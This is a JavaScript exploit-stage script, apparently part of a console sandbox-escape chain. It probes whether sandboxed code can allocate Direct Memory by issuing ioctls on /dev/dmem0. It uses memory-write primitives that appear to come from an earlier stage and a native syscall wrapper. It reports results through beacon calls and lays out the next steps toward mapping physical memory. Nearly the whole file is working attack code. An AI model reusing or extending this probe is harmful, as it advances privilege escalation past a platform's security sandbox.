// Finding 1 — F1-A Probe: can the sandbox ALLOCATE Direct Memory? (last F1 blocker)
//
// Console-proven: /dev/dmem0..2 open from the sandbox (fd 8/9/10) but a fresh blockpool
// container holds no DMEM, so the expand ioctl 0xc020a801 fails. finding1-dmem-alloc-abi.md:
// the DMEM allocate backend is ioctl(dmem_fd, 0xc0288011, &a) (_IOWR(0x80,1,0x28), the
// sceKernelAllocateMainDirectMemory path), which carves from the SYSTEM-GLOBAL container
// pool, sits in the NON-privileged ioctl tier (same gate open() already passed), and on
// success returns 0 and writes the physical DMEM offset back into a[0x00]. It feeds the
// same process container the blockpool expand later sources from.
//
// This probe ISOLATES the one risky new primitive (a write ioctl — kernel-derived HIGH-conf
// struct, but a wrong 0x28 layout is the riskiest call, and a hard fault here would lose all
// beacons). It does NOT yet expand/mmap; that is the next run once allocate is confirmed.
//   1. read-only size query 0xc0288004 (safe): a[0]=memoryType -> a+0x08 start, a+0x10
//      largest-free size, a+0x18 align. Tells us there IS allocatable DMEM.
//   2. allocate 0xc0288011: len=2MiB, align=2MiB, memoryType=0 (WB_ONION). Success = ret 0
//      and physOff (a+0x00) != 0. Reversible via release 0x80188025; nothing dereferenced.
//
// Swap over payload.js. Fallbacks: bp_expand.js, bp_query.js, dce_leak.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const DMEM_AVAIL = 0xc0288004n; // _IOWR(0x80,4,0x28): AvailableDirectMemorySize (read-only)
const DMEM_ALLOC_MAIN = 0xc0288011n; // _IOWR(0x80,0x11,0x28): AllocateMainDirectMemory
// O_RDWR, O_NONBLOCK from core.js — do not redeclare.
const ALLOC_LEN = 0x200000n; // 2 MiB (64 KiB-multiple)
const ALLOC_ALIGN = 0x200000n; // 2 MiB (power-of-two, >= 64 KiB)
const MEM_TYPE = 0; // WB_ONION (main, CPU-cacheable)
const SEARCH_END = 0x5000000000n; // ignored for 0xc0288011 but set for parity

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // query buffer (0x28): a[0]=memoryType in, start/size/align out
  const qb = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(qb + i, 0n);
  write32(qb + 0x00, MEM_TYPE);

  // allocate buffer (0x28): searchStart(out)/searchEnd/len/align/memType
  const ab = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x00, 0n); // searchStart (OUT: physOffset on success)
  write64(ab + 0x08, SEARCH_END);
  write64(ab + 0x10, ALLOC_LEN);
  write64(ab + 0x18, ALLOC_ALIGN);
  write32(ab + 0x20, MEM_TYPE);
  write32(ab + 0x24, 0);

  const open = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const query = poc_syscall(SYS_IOCTL, [0, DMEM_AVAIL, qb]); // arg0 fd patched at runtime
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_MAIN, ab]); // arg0 fd patched at runtime
  open.forward = [
    { to: query, arg: 0 },
    { to: alloc, arg: 0 },
  ];

  // slots: 0 getpid, 1 open(fd), 2 query(ret), 3 alloc(ret)
  st = { open: 1, query: 2, alloc: 3, qb_off: qb - backing, ab_off: ab - backing };
  return [open, query, alloc];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}
function u64_off(off) {
  const lo = stage_view.getUint32(off, true) >>> 0;
  const hi = stage_view.getUint32(off + 4, true) >>> 0;
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!st) {
    beacon('BPA', 'state missing');
    flush_beacons();
    return;
  }
  const fd = res32(st.open);
  const qr = res32(st.query);
  const ar = res32(st.alloc);
  const q_start = u64_off(st.qb_off + 0x08);
  const q_size = u64_off(st.qb_off + 0x10);
  const q_align = u64_off(st.qb_off + 0x18);
  const phys = u64_off(st.ab_off + 0x00);

  beacon('BPA', `dmem0_fd=${fd} query_ret=${qr} avail_start=0x${q_start.toString(16)} avail_largest=0x${q_size.toString(16)} avail_align=0x${q_align.toString(16)}`);
  beacon('BPA', `alloc_ret=${ar} physOffset=0x${phys.toString(16)}`);

  let verdict;
  if (ar === 0 && phys !== 0n) {
    verdict = 'ALLOCATE OK -> DMEM reachable unprivileged; next run: blockpool_open -> expand(0xc020a801) -> mmap(0x33)';
  } else if (fd < 0) {
    verdict = 'dmem0 open failed this run (unexpected — opened last run); retry';
  } else if (qr === 0 && q_size === 0n) {
    verdict = 'query ok but largest-free=0 for memoryType 0 -> try another memoryType (3=WC_GARLIC) or container';
  } else {
    verdict = `allocate failed (ret=${ar}); query_ret=${qr}. If query ok+size>0, re-check 0x28 struct offsets / try 0xc0288001 w/ search range`;
  }
  beacon('BPA', `verdict: ${verdict}`);
  flush_beacons();
}
